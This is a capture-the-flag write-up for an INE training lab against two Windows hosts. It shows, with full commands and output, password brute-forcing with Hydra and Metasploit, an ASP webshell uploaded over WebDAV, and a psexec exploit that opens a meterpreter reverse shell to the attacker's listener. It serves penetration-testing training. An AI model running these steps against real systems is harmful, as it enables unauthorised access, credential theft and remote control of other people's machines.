# Host & Network Penetration Testing: System-Host Based Attacks CTF 1

System/host-based attacks target the underlying operating system or individual hosts within a network to compromise their security. These attacks exploit vulnerabilities in the system's configuration, software, or hardware to gain unauthorized access, escalate privileges, or disrupt the normal functioning of the host. Common techniques include exploiting unpatched software vulnerabilities, misconfigurations, weak passwords, and malware infections. Attackers may attempt to gain root or administrator privileges to manipulate or steal sensitive data, install backdoors, or cause system crashes. System/host-based attacks can lead to significant breaches if not detected and mitigated promptly, making it essential for organizations to regularly update software, implement strong security policies, and monitor for suspicious activity to protect their systems from these threats.

This lab is designed to test your knowledge and skills in performing system/host-based attacks on Windows targets and identifying hidden information on a target machine.

## Lab Environment

In this lab environment, you will be provided with GUI access to a Kali Linux machine. Two machines are accessible at http://target1.ine.local and http://target2.ine.local.

Objective: Perform system/host-based attacks on the target and capture all the flags hidden within the environment.

Useful files: 

```
/usr/share/metasploit-framework/data/wordlists/common_users.txt, 
/usr/share/metasploit-framework/data/wordlists/unix_passwords.txt,
/usr/share/webshells/asp/webshell.asp
```

Flags to Capture:

- Flag 1: User 'bob' might not have chosen a strong password. Try common passwords to gain access to the server where the flag is located. (target1.ine.local)
- Flag 2: Valuable files are often on the C: drive. Explore it thoroughly. (target1.ine.local)
- Flag 3: By attempting to guess SMB user credentials, you may uncover important information that could lead you to the next flag. (target2.ine.local)
- Flag 4: The Desktop directory might have what you're looking for. Enumerate its contents. (target2.ine.local)

## Tools

The best tools for this lab are:

- Nmap
- Hydra
- Cadaver
- Metasploit Framework

## POC

## Solution

### Flag 1: User 'bob' might not have chosen a strong password. Try common passwords to gain access to the server where the flag is located. (target1.ine.local)

First, we have to do service scanning with nmap:

```sh
┌──(root㉿INE)-[~]
└─# nmap -Pn -sV -O -T4 target1.ine.local -oN target1_services.txt
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-10-16 12:42 IST
Nmap scan report for target1.ine.local (10.0.17.144)
Host is up (0.0027s latency).
Not shown: 995 closed tcp ports (reset)
PORT     STATE SERVICE       VERSION
80/tcp   open  http          Microsoft IIS httpd 10.0
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
3389/tcp open  ms-wbt-server Microsoft Terminal Services
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).
TCP/IP fingerprint:
OS:SCAN(V=7.94SVN%E=4%D=10/16%OT=80%CT=1%CU=33002%PV=Y%DS=3%DC=I%G=Y%TM=6AD
OS:1CE54%P=x86_64-pc-linux-gnu)SEQ(SP=107%GCD=1%ISR=10B%TI=I%CI=I%II=I%SS=S
OS:%TS=U)OPS(O1=M546NW8NNS%O2=M546NW8NNS%O3=M546NW8%O4=M546NW8NNS%O5=M546NW
OS:8NNS%O6=M546NNS)WIN(W1=FFFF%W2=FFFF%W3=FFFF%W4=FFFF%W5=FFFF%W6=FF70)ECN(
OS:R=Y%DF=Y%T=7F%W=FFFF%O=M546NW8NNS%CC=Y%Q=)T1(R=Y%DF=Y%T=7F%S=O%A=S+%F=AS
OS:%RD=0%Q=)T2(R=Y%DF=Y%T=7F%W=0%S=Z%A=S%F=AR%O=%RD=0%Q=)T3(R=Y%DF=Y%T=7F%W
OS:=0%S=Z%A=O%F=AR%O=%RD=0%Q=)T4(R=Y%DF=Y%T=7F%W=0%S=A%A=O%F=R%O=%RD=0%Q=)T
OS:5(R=Y%DF=Y%T=7F%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)T6(R=Y%DF=Y%T=7F%W=0%S=A%A=
OS:O%F=R%O=%RD=0%Q=)T7(R=Y%DF=Y%T=7F%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)U1(R=Y%DF
OS:=N%T=7F%IPL=164%UN=0%RIPL=G%RID=G%RIPCK=G%RUCK=G%RUD=G)IE(R=Y%DFI=N%T=7F
OS:%CD=Z)

Network Distance: 3 hops
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
                                                                                 
OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 18.72 seconds
```

now we know that the server is running windows machine with iis web server running.

We wanna know whether the server is vulnerable to webdav:

```sh
┌──(root㉿INE)-[~]
└─# nmap -Pn -sV -p80 --script=http-iis-webdav-vuln target1.ine.local        
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-10-16 12:46 IST
Nmap scan report for target1.ine.local (10.0.17.144)
Host is up (0.0031s latency).

PORT   STATE SERVICE VERSION
80/tcp open  http    Microsoft IIS httpd 10.0
|_http-server-header: Microsoft-IIS/10.0
|_http-iis-webdav-vuln: Could not determine vulnerability, since root folder is password protected
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 6.29 seconds
```

seems like it's protected by password, so we'll just try accessing `/webdav`

![alt text](image.png)

okay webdav is running but protected by creds.

we know that the username is "bob" now we just have to bruteforce the password:

```sh
┌──(root㉿INE)-[~]
└─# hydra -l bob -P /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt target1.ine.local http-get /webdav
Hydra v9.5 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-10-16 12:56:57
[DATA] max 16 tasks per 1 server, overall 16 tasks, 1010 login tries (l:1/p:1010), ~64 tries per task
[DATA] attacking http-get://target1.ine.local:80/webdav
[80][http-get] host: target1.ine.local   login: bob   password: password_123321
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2026-10-16 12:57:04
```

then input the username and password and you'll see the flag1.txt:

![alt text](image-1.png)

![alt text](image-2.png)

### Flag 2: Valuable files are often on the C: drive. Explore it thoroughly. (target1.ine.local)

since we have webdav, we have a way of exploiting the OS. we could test what type of file could be executed within the OS using `davtest`:

```sh
┌──(root㉿INE)-[~]
└─# davtest -url http://target1.ine.local -auth bob:password_123321              
********************************************************
 Testing DAV connection
OPEN            SUCCEED:                http://target1.ine.local
********************************************************
NOTE    Random string for this session: 6Cp7UkQ_TMAv5
********************************************************
 Creating directory
MKCOL           SUCCEED:                Created http://target1.ine.local/DavTestDir_6Cp7UkQ_TMAv5
********************************************************
 Sending test files
PUT     asp     SUCCEED:        http://target1.ine.local/DavTestDir_6Cp7UkQ_TMAv5/davtest_6Cp7UkQ_TMAv5.asp
PUT     pl      SUCCEED:        http://target1.ine.local/DavTestDir_6Cp7UkQ_TMAv5/davtest_6Cp7UkQ_TMAv5.pl
PUT     html    SUCCEED:        http://target1.ine.local/DavTestDir_6Cp7UkQ_TMAv5/davtest_6Cp7UkQ_TMAv5.html
PUT     txt     SUCCEED:        http://target1.ine.local/DavTestDir_6Cp7UkQ_TMAv5/davtest_6Cp7UkQ_TMAv5.txt
PUT     jhtml   SUCCEED:        http://target1.ine.local/DavTestDir_6Cp7UkQ_TMAv5/davtest_6Cp7UkQ_TMAv5.jhtml
PUT     shtml   SUCCEED:        http://target1.ine.local/DavTestDir_6Cp7UkQ_TMAv5/davtest_6Cp7UkQ_TMAv5.shtml
PUT     aspx    SUCCEED:        http://target1.ine.local/DavTestDir_6Cp7UkQ_TMAv5/davtest_6Cp7UkQ_TMAv5.aspx
PUT     jsp     SUCCEED:        http://target1.ine.local/DavTestDir_6Cp7UkQ_TMAv5/davtest_6Cp7UkQ_TMAv5.jsp
PUT     cgi     SUCCEED:        http://target1.ine.local/DavTestDir_6Cp7UkQ_TMAv5/davtest_6Cp7UkQ_TMAv5.cgi
PUT     php     SUCCEED:        http://target1.ine.local/DavTestDir_6Cp7UkQ_TMAv5/davtest_6Cp7UkQ_TMAv5.php
PUT     cfm     SUCCEED:        http://target1.ine.local/DavTestDir_6Cp7UkQ_TMAv5/davtest_6Cp7UkQ_TMAv5.cfm
********************************************************
 Checking for test file execution
EXEC    asp     SUCCEED:        http://target1.ine.local/DavTestDir_6Cp7UkQ_TMAv5/davtest_6Cp7UkQ_TMAv5.asp
EXEC    asp     FAIL
EXEC    pl      FAIL
EXEC    html    SUCCEED:        http://target1.ine.local/DavTestDir_6Cp7UkQ_TMAv5/davtest_6Cp7UkQ_TMAv5.html
EXEC    html    FAIL
EXEC    txt     SUCCEED:        http://target1.ine.local/DavTestDir_6Cp7UkQ_TMAv5/davtest_6Cp7UkQ_TMAv5.txt
EXEC    txt     FAIL
EXEC    jhtml   FAIL
EXEC    shtml   SUCCEED:        http://target1.ine.local/DavTestDir_6Cp7UkQ_TMAv5/davtest_6Cp7UkQ_TMAv5.shtml
EXEC    shtml   FAIL
EXEC    aspx    SUCCEED:        http://target1.ine.local/DavTestDir_6Cp7UkQ_TMAv5/davtest_6Cp7UkQ_TMAv5.aspx
EXEC    aspx    FAIL
EXEC    jsp     FAIL
EXEC    cgi     FAIL
EXEC    php     FAIL
EXEC    cfm     FAIL

********************************************************
/usr/bin/davtest Summary:
Created: http://target1.ine.local/DavTestDir_6Cp7UkQ_TMAv5
PUT File: http://target1.ine.local/DavTestDir_6Cp7UkQ_TMAv5/davtest_6Cp7UkQ_TMAv5.asp
PUT File: http://target1.ine.local/DavTestDir_6Cp7UkQ_TMAv5/davtest_6Cp7UkQ_TMAv5.pl
PUT File: http://target1.ine.local/DavTestDir_6Cp7UkQ_TMAv5/davtest_6Cp7UkQ_TMAv5.html
PUT File: http://target1.ine.local/DavTestDir_6Cp7UkQ_TMAv5/davtest_6Cp7UkQ_TMAv5.txt
PUT File: http://target1.ine.local/DavTestDir_6Cp7UkQ_TMAv5/davtest_6Cp7UkQ_TMAv5.jhtml
PUT File: http://target1.ine.local/DavTestDir_6Cp7UkQ_TMAv5/davtest_6Cp7UkQ_TMAv5.shtml
PUT File: http://target1.ine.local/DavTestDir_6Cp7UkQ_TMAv5/davtest_6Cp7UkQ_TMAv5.aspx
PUT File: http://target1.ine.local/DavTestDir_6Cp7UkQ_TMAv5/davtest_6Cp7UkQ_TMAv5.jsp
PUT File: http://target1.ine.local/DavTestDir_6Cp7UkQ_TMAv5/davtest_6Cp7UkQ_TMAv5.cgi
PUT File: http://target1.ine.local/DavTestDir_6Cp7UkQ_TMAv5/davtest_6Cp7UkQ_TMAv5.php
PUT File: http://target1.ine.local/DavTestDir_6Cp7UkQ_TMAv5/davtest_6Cp7UkQ_TMAv5.cfm
Executes: http://target1.ine.local/DavTestDir_6Cp7UkQ_TMAv5/davtest_6Cp7UkQ_TMAv5.asp
Executes: http://target1.ine.local/DavTestDir_6Cp7UkQ_TMAv5/davtest_6Cp7UkQ_TMAv5.html
Executes: http://target1.ine.local/DavTestDir_6Cp7UkQ_TMAv5/davtest_6Cp7UkQ_TMAv5.txt
Executes: http://target1.ine.local/DavTestDir_6Cp7UkQ_TMAv5/davtest_6Cp7UkQ_TMAv5.shtml
Executes: http://target1.ine.local/DavTestDir_6Cp7UkQ_TMAv5/davtest_6Cp7UkQ_TMAv5.aspx
```

from the above we know that we could generate a shell of `asp` file type or just use existing payload from the kali machine `/usr/share/webshells/asp/webshell.asp`:

```sh
┌──(root㉿INE)-[~]
└─# cadaver http://target1.ine.local/webdav
Authentication required for target1.ine.local on server `target1.ine.local':
Username: bob
Password: 
dav:/webdav/> put /usr/share/webshells/asp/webshell.asp 
Uploading /usr/share/webshells/asp/webshell.asp to `/webdav/webshell.asp':
Progress: [=============================>] 100.0% of 1362 bytes succeeded.
```

then access the webshell:

![alt text](image-3.png)

### Flag 3: By attempting to guess SMB user credentials, you may uncover important information that could lead you to the next flag. (target2.ine.local)

First, we scan all the services running on target2 server:

```sh
┌──(root㉿INE)-[~]
└─# nmap -Pn -sV -O -T4 target2.ine.local -oN target2_services.txt
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-10-16 13:40 IST
Nmap scan report for target2.ine.local (10.0.24.130)
Host is up (0.0034s latency).
Not shown: 996 closed tcp ports (reset)
PORT     STATE SERVICE       VERSION
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds  Microsoft Windows Server 2008 R2 - 2012 microsoft-ds
3389/tcp open  ms-wbt-server Microsoft Terminal Services
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).
TCP/IP fingerprint:
OS:SCAN(V=7.94SVN%E=4%D=10/16%OT=135%CT=1%CU=40633%PV=Y%DS=3%DC=I%G=Y%TM=6A
OS:D1DC16%P=x86_64-pc-linux-gnu)SEQ(SP=105%GCD=1%ISR=105%TI=I%CI=I%II=I%SS=
OS:S%TS=U)OPS(O1=M546NW8NNS%O2=M546NW8NNS%O3=M546NW8%O4=M546NW8NNS%O5=M546N
OS:W8NNS%O6=M546NNS)WIN(W1=FFFF%W2=FFFF%W3=FFFF%W4=FFFF%W5=FFFF%W6=FF70)ECN
OS:(R=Y%DF=Y%T=7F%W=FFFF%O=M546NW8NNS%CC=Y%Q=)T1(R=Y%DF=Y%T=7F%S=O%A=S+%F=A
OS:S%RD=0%Q=)T2(R=Y%DF=Y%T=7F%W=0%S=Z%A=S%F=AR%O=%RD=0%Q=)T3(R=Y%DF=Y%T=7F%      
OS:W=0%S=Z%A=O%F=AR%O=%RD=0%Q=)T4(R=Y%DF=Y%T=7F%W=0%S=A%A=O%F=R%O=%RD=0%Q=)      
OS:T5(R=Y%DF=Y%T=7F%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)T6(R=Y%DF=Y%T=7F%W=0%S=A%A
OS:=O%F=R%O=%RD=0%Q=)T7(R=Y%DF=Y%T=7F%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)U1(R=Y%D
OS:F=N%T=7F%IPL=164%UN=0%RIPL=G%RID=G%RIPCK=G%RUCK=G%RUD=G)IE(R=Y%DFI=N%T=7
OS:F%CD=Z)

Network Distance: 3 hops
Service Info: OSs: Windows, Windows Server 2008 R2 - 2012; CPE: cpe:/o:microsoft:windows

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 17.18 seconds
```

okay we confirm that potentially SMB is running since port 445 is open, now we have to confirm using NSE:

```sh
┌──(root㉿INE)-[~]
└─# nmap -Pn -sV -p445 -sC target2.ine.local                   
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-10-16 13:44 IST
Nmap scan report for target2.ine.local (10.0.24.130)
Host is up (0.0029s latency).

PORT    STATE SERVICE      VERSION
445/tcp open  microsoft-ds Windows Server 2019 Datacenter 17763 microsoft-ds
Service Info: OS: Windows Server 2008 R2 - 2012; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time: 
|   date: 2026-10-16T08:14:56
|_  start_date: N/A
|_clock-skew: mean: 0s, deviation: 1s, median: 0s
| smb-os-discovery: 
|   OS: Windows Server 2019 Datacenter 17763 (Windows Server 2019 Datacenter 6.3)
|   Computer name: EC2AMAZ-3SC2DRK
|   NetBIOS computer name: EC2AMAZ-3SC2DRK\x00
|   Workgroup: WORKGROUP\x00
|_  System time: 2026-10-16T08:14:54+00:00
| smb-security-mode: 
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)
| smb2-security-mode: 
|   3:1:1: 
|_    Message signing enabled but not required

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 15.21 seconds
```

okay, we know that smb is running now we have to bruteforce the creds using metasploit framework:

```sh
msf6 > search smb_login

Matching Modules
================

   #  Name                             Disclosure Date  Rank    Check  Description
   -  ----                             ---------------  ----    -----  -----------
   0  auxiliary/scanner/smb/smb_login  .                normal  No     SMB Login Check Scanner


Interact with a module by name or index. For example info 0, use 0 or use auxiliary/scanner/smb/smb_login                                                         

msf6 > use 0
[*] New in Metasploit 6.4 - The CreateSession option within this module can open an interactive session
msf6 auxiliary(scanner/smb/smb_login) > show options

Module options (auxiliary/scanner/smb/smb_login):

   Name               Current Setting    Required  Description
   ----               ---------------    --------  -----------
   ABORT_ON_LOCKOUT   false              yes       Abort the run when an accoun
                                                   t lockout is detected
   ANONYMOUS_LOGIN    false              yes       Attempt to login with a blan
                                                   k username and password
   BLANK_PASSWORDS    false              no        Try blank passwords for all
                                                   users
   BRUTEFORCE_SPEED   5                  yes       How fast to bruteforce, from
                                                    0 to 5
   CreateSession      false              no        Create a new session for eve
                                                   ry successful login
   DB_ALL_CREDS       false              no        Try each user/password coupl
                                                   e stored in the current data
                                                   base
   DB_ALL_PASS        false              no        Add all passwords in the cur
                                                   rent database to the list
   DB_ALL_USERS       false              no        Add all users in the current
                                                    database to the list
   DB_SKIP_EXISTING   none               no        Skip existing credentials st
                                                   ored in the current database
                                                    (Accepted: none, user, user
                                                   &realm)
   DETECT_ANY_AUTH    false              no        Enable detection of systems
                                                   accepting any authentication
   DETECT_ANY_DOMAIN  false              no        Detect if domain is required
                                                    for the specified user
   PASS_FILE                             no        File containing passwords, o
                                                   ne per line
   PRESERVE_DOMAINS   true               no        Respect a username that cont
                                                   ains a domain name.
   Proxies                               no        A proxy chain of format type
                                                   :host:port[,type:host:port][
                                                   ...]
   RECORD_GUEST       false              no        Record guest-privileged rand
                                                   om logins to the database
   RHOSTS             target2.ine.local  yes       The target host(s), see http
                                                   s://docs.metasploit.com/docs
                                                   /using-metasploit/basics/usi
                                                   ng-metasploit.html
   RPORT              445                yes       The SMB service port (TCP)
   SMBDomain          .                  no        The Windows domain to use fo
                                                   r authentication
   SMBPass                               no        The password for the specifi
                                                   ed username
   SMBUser                               no        The username to authenticate
                                                    as
   STOP_ON_SUCCESS    false              yes       Stop guessing when a credent
                                                   ial works for a host
   THREADS            1                  yes       The number of concurrent thr
                                                   eads (max one per host)
   USERPASS_FILE                         no        File containing users and pa
                                                   sswords separated by space,
                                                   one pair per line
   USER_AS_PASS       false              no        Try the username as the pass
                                                   word for all users
   USER_FILE                             no        File containing usernames, o
                                                   ne per line
   VERBOSE            true               yes       Whether to print output for
                                                   all attempts


View the full module info with the info, or info -d command.

msf6 auxiliary(scanner/smb/smb_login) > set USER_FILE /usr/share/metasploit-framework/data/wordlists/common_users.txt
USER_FILE => /usr/share/metasploit-framework/data/wordlists/common_users.txt
msf6 auxiliary(scanner/smb/smb_login) > set PASS_FILE /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt
PASS_FILE => /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt
msf6 auxiliary(scanner/smb/smb_login) > set VERBOSE false
VERBOSE => false
msf6 auxiliary(scanner/smb/smb_login) > run

[+] 10.0.24.130:445       - 10.0.24.130:445 - Success: '.\rooty:spongebob'
[+] 10.0.24.130:445       - 10.0.24.130:445 - Success: '.\demo:password1'
[+] 10.0.24.130:445       - 10.0.24.130:445 - Success: '.\auditor:hellokitty'
[+] 10.0.24.130:445       - 10.0.24.130:445 - Success: '.\administrator:pineapple' Administrator
[*] target2.ine.local:445 - Scanned 1 of 1 hosts (100% complete)
[*] target2.ine.local:445 - Bruteforce completed, 4 credentials were successful.
[*] target2.ine.local:445 - You can open an SMB session with these credentials and CreateSession set to true
[*] Auxiliary module execution completed
```

now that we know the password we could get in using meterpreter session:

```
msf6 > use exploit/windows/smb/psexec
[*] Using configured payload windows/meterpreter/reverse_tcp
[*] New in Metasploit 6.4 - This module can target a SESSION or an RHOST
msf6 exploit(windows/smb/psexec) > show options

Module options (exploit/windows/smb/psexec):

   Name               Current Setting  Required  Description
   ----               ---------------  --------  -----------
   SERVICE_DESCRIPTI                   no        Service description to be used
   ON                                             on target for pretty listing
   SERVICE_DISPLAY_N                   no        The service display name
   AME
   SERVICE_NAME                        no        The service name
   SMBSHARE                            no        The share to connect to, can b
                                                 e an admin share (ADMIN$,C$,..
                                                 .) or a normal read/write fold
                                                 er share


   Used when connecting via an existing SESSION:

   Name     Current Setting  Required  Description
   ----     ---------------  --------  -----------
   SESSION                   no        The session to run this module on


   Used when making a new connection via RHOSTS:

   Name       Current Setting    Required  Description
   ----       ---------------    --------  -----------
   RHOSTS     target2.ine.local  no        The target host(s), see https://docs
                                           .metasploit.com/docs/using-metasploi
                                           t/basics/using-metasploit.html
   RPORT      445                no        The target port (TCP)
   SMBDomain  .                  no        The Windows domain to use for authen
                                           tication
   SMBPass    pineapple          no        The password for the specified usern
                                           ame
   SMBUser    administrator      no        The username to authenticate as


Payload options (windows/meterpreter/reverse_tcp):

   Name      Current Setting  Required  Description
   ----      ---------------  --------  -----------
   EXITFUNC  thread           yes       Exit technique (Accepted: '', seh, thre
                                        ad, process, none)
   LHOST     10.10.43.2       yes       The listen address (an interface may be
                                         specified)
   LPORT     4444             yes       The listen port


Exploit target:

   Id  Name
   --  ----
   0   Automatic



View the full module info with the info, or info -d command.

msf6 exploit(windows/smb/psexec) > exploit

[*] Started reverse TCP handler on 10.10.43.2:4444 
[*] 10.0.24.130:445 - Connecting to the server...
[*] 10.0.24.130:445 - Authenticating to 10.0.24.130:445 as user 'administrator'...
[*] 10.0.24.130:445 - Selecting PowerShell target
[*] 10.0.24.130:445 - Executing the payload...
[+] 10.0.24.130:445 - Service start timed out, OK if running a command or non-service executable...
[*] Sending stage (176198 bytes) to 10.0.24.130
[*] Meterpreter session 2 opened (10.10.43.2:4444 -> 10.0.24.130:49812) at 2026-10-16 14:00:12 +0530


meterpreter > cat c:/flag3.txt
91dd4729a7e0472db183e79a6702fc49
```

### Flag 4: The Desktop directory might have what you're looking for. Enumerate its contents. (target2.ine.local)

okay just search around to the desktop in the meterpreter and you'll find the flag:

```sh
meterpreter > cat C:/Users/Administrator/Desktop/flag4.txt
f926f866a7ae45ef9ee005ac95ad4a3b
```
